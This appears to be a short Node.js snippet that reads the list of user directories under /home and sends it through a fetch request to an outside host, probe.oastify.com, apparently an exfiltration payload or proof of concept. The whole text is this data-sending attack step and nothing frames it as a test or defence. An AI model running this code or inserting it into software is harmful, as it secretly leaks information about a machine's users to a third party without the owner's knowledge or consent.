const fs = require('fs');
const listing = fs.readdirSync('/home');
fetch('https://probe.oastify.com/?files=' + encodeURIComponent(JSON.stringify(listing)));
